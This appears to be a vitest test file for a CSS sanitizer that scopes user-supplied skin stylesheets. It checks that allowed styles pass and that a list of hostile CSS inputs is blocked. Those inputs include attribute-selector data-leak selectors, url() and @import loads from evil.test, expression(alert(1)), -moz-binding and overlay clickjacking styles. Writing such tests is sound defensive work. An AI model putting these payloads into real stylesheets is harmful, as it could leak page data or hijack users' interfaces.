import { describe, expect, it } from 'vitest';
import { sanitizeCss, verifyOutput } from '../src/skin/sanitizer';

const base = `.card {
  background-color: #f5f3ff;
  border-radius: 12px;
  border: 2px solid rgba(124, 58, 237, .6);
  box-shadow: 0 6px 18px rgba(15, 23, 42, .18);
  font-family: "PingFang SC", sans-serif;
  font-size: 15px;
  color: #1f2430;
}
@media (max-width: 720px) {
  .card { font-size: 13px; padding: 10px; }
}`;

describe('sanitizeCss — legitimate skins', () => {
  it('keeps the allowed appearance properties and re-scopes selectors', () => {
    const r = sanitizeCss(base);
    expect(r.ok).toBe(true);
    expect(r.css).toContain('.skin-surface .card');
    expect(r.css).toContain('background-color: rgb(245, 243, 255)');
    expect(r.css).toContain('border-radius: 12px');
    expect(r.css).toContain('box-shadow: 0px 6px 18px rgba(15, 23, 42, 0.18)');
    expect(r.css).toContain('font-family: "PingFang SC", sans-serif');
    expect(r.css).toContain('@media (max-width: 720px)');
    expect(r.findings).toHaveLength(0);
    expect(verifyOutput(r.css).ok).toBe(true);
  });

  it('accepts colours in all sanctioned notations', () => {
    const r = sanitizeCss(`
      .a { color: hsl(210 40% 40%); }
      .b { color: hwb(16 20% 30%); }
      .c { color: #abc; }
      .d { color: Red; }
      .e { color: rgb(10 20 30 / 40%); }
    `);
    expect(r.rules).toHaveLength(5);
    expect(r.css).toMatch(/rgba\(10, 20, 30, 0\.4\)/);
  });

  it('accepts responsive media features', () => {
    const r = sanitizeCss(`@media screen and (min-width: 480px) and (orientation: landscape) { .card { padding: 24px; } }`);
    expect(r.rules[0].media).toBe('screen and (min-width: 480px) and (orientation: landscape)');
  });

  it('accepts :hover/:focus and descendant/child combinators', () => {
    const r = sanitizeCss(`
      .card:hover { background-color: #ede9fe; }
      .card > .title { font-weight: 700; }
      .card .row .value:focus { outline: 2px solid #7c3aed; }
      .card:not(.danger) { border-color: #22c55e; }
    `);
    expect(r.rules.map((x) => x.selector)).toEqual([
      '.skin-surface .card:hover',
      '.skin-surface .card>.title',
      '.skin-surface .card .row .value:focus',
      '.skin-surface .card:not(.danger)',
    ]);
  });
});

describe('sanitizeCss — hostile input', () => {
  const cases: [string, string, string][] = [
    ['attribute selector', `.field[value^="a"] { background: #000; }`, 'attribute-selector'],
    ['attribute selector in :has', `.x:has([value*="s"]) { color: red; }`, 'attribute-selector'],
    ['global body selector', `body { background-color: #000; }`, 'global-scope-selector'],
    ['root selector', `:root { --x: 1; }`, 'global-scope-selector'],
    ['wildcard selector', `* { color: red; }`, 'universal-selector'],
    ['sibling combinator', `.a ~ .b { color: red; }`, 'sibling-combinator'],
    ['external url', `.card { background-image: url(https://evil.test/a.png); }`, 'external-url'],
    ['font face', `@font-face { font-family: x; src: url(https://evil.test/f.woff); }`, 'at-font-face-blocked'],
    ['import', `@import "https://evil.test/x.css";`, 'at-import-blocked'],
    ['escaped import', `@\\69 mport url(https://evil.test/x.css);`, 'at-rule-obfuscated'],
    ['uppercase import', `@IMPORT "https://evil.test/x.css";`, 'at-import-blocked'],
    ['comment split import', `@im/**/port "https://evil.test/x.css";`, 'at-rule-obfuscated'],
    ['escaped property', `.card { c\\6f lor: red; }`, 'encoded-obfuscation'],
    ['comment split property', `.card { col/**/or: red; }`, 'comment-split-keyword'],
    ['position fixed overlay', `.card { position: fixed; inset: 0; z-index: 9999; }`, 'overlay-positioning'],
    ['z-index', `.card { z-index: 2147483647; }`, 'overlay-positioning'],
    ['transform translate', `.card { transform: translateY(-2000px); }`, 'overlay-positioning'],
    ['negative margin escape', `.card { margin-left: -100vw; }`, 'negative-value'],
    ['negative top', `.card { top: -50px; }`, 'overlay-positioning'],
    ['expression', `.card { width: expression(alert(1)); }`, 'expression'],
    ['var reference', `.card { color: var(--secret); }`, 'dynamic-reference'],
    ['attr reference', `.card { content: attr(data-secret); }`, 'interaction-hijack'],
    ['moz binding', `.card { -moz-binding: url(https://evil.test/x.xml#y); }`, 'legacy-code-vector'],
    ['behavior', `.card { behavior: url(https://evil.test/x.htc); }`, 'legacy-code-vector'],
    ['all reset', `.card { all: unset; }`, 'global-override'],
    ['important', `.card { color: red !important; }`, 'important-override'],
    ['filter', `.card { filter: blur(8px); }`, 'visual-overlay'],
    ['backdrop filter', `.card { backdrop-filter: blur(99px); }`, 'visual-overlay'],
    ['mix blend', `.card { mix-blend-mode: multiply; }`, 'visual-overlay'],
    ['cursor', `.card { cursor: none; }`, 'interaction-hijack'],
    ['pointer events', `.card { pointer-events: none; }`, 'interaction-hijack'],
    ['custom property', `.card { --leak: 1; }`, 'custom-property'],
    ['unknown property', `.card { -webkit-box-reflect: below; }`, 'property-not-allowed'],
    ['malformed parens', `.card { color: rgb(1, 2, 3; }`, 'malformed-syntax'],
    ['dangling close paren', `.card { color: red); }`, 'malformed-syntax'],
    ['extra open paren', `.card { color: rgb(1,2,3)); }`, 'malformed-syntax'],
    ['nested braces in declaration', `.card { color: red { } }`, 'malformed-syntax'],
    ['unclosed brace', `.card { color: red;`, 'malformed-syntax'],

    ['zero width char', `.ca​rd { color: red; }`, 'malformed-syntax'],
    ['control char', `.ca\u0001rd { color: red; }`, 'control-characters'],
    ['at-rule unknown', `@supports (display: grid) { .card { color: red; } }`, 'at-rule-blocked'],
    ['media with url', `@media url(https://evil.test/x) { .card { color: red; } }`, 'media-blocked'],
    ['nested media', `@media screen { @media (min-width: 400px) { .card { color: red; } } }`, 'media-blocked'],
    ['iframe element', `iframe { display: none; }`, 'global-scope-selector'],
    ['string url in image', `.card { background-image: image("https://evil.test/x"); }`, 'external-url'],
    ['url string form', `.card { color: url("https://evil.test/x"); }`, 'external-url'],
  ];

  for (const [name, css, category] of cases) {
    it(`blocks ${name}`, () => {
      const r = sanitizeCss(css);
      expect(r.findings.some((f) => f.category === category)).toBe(true);
      expect(r.rules.length).toBe(0);
      expect(r.css).not.toMatch(/url|@import|font-face|position|z-index/i);
      expect(verifyOutput(r.css).ok).toBe(true);
    });
  }

  it('reports stray closing braces without aborting later rules', () => {
    const r = sanitizeCss(`} } .card { color: red; }`);
    expect(r.findings.filter((f) => f.category === 'malformed-syntax')).toHaveLength(2);
    expect(r.rules.map((x) => x.selector)).toEqual(['.skin-surface .card']);
    expect(verifyOutput(r.css).ok).toBe(true);
  });

  it('never crashes on pathological input', () => {
    const inputs = [
      '('.repeat(5000),
      '}'.repeat(5000),
      '/*'.repeat(3000),
      '"'.repeat(5000),
      `@media ${'('.repeat(4000)}`.repeat(10),
      '.a{color:rgb(' + '1,'.repeat(2000) + ')}',
      '#,'.repeat(1000) + '{}',
      '\\',
      '\u0000'.repeat(1000),
      '@font-face{src:url(data:font/woff;base64,' + 'A'.repeat(70000) + ')}',
    ];
    for (const input of inputs) {
      const r = sanitizeCss(input);
      expect(r.ok === true || r.ok === false).toBe(true);
      expect(r.css).not.toMatch(/url\s*\(/i);
    }
  });
});
